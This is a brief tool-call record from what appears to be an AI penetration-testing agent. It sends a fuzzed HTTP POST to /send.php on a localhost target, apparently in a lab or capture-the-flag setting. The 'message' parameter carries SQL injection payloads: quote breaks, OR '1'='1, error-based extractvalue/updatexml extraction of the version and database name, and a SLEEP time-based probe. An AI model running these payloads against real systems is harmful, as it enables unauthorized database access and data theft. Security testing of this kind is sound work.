# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"缺 fullname 触发 200 回显页，叠加 message/fullname 报错载荷看能否反射 SQL 错误","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1500,"max-requests":10,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\nemail=e@t.com\u0026phone=1\u0026subject=s{{params(x)}}","redirect-times":0,"timeout":20,"variables":{"x":["","\u0026message=1","\u0026message=1'","\u0026message=' OR '1'='1","\u0026message=1 AND extractvalue(1,concat(0x7e,version()))","\u0026message=1 AND updatexml(1,concat(0x7e,database()),1)","\u0026message=1 ORDER BY 99","\u0026message=1' AND SLEEP(2)-- -"]}},"identifier":"warning_echo_probe"}
```

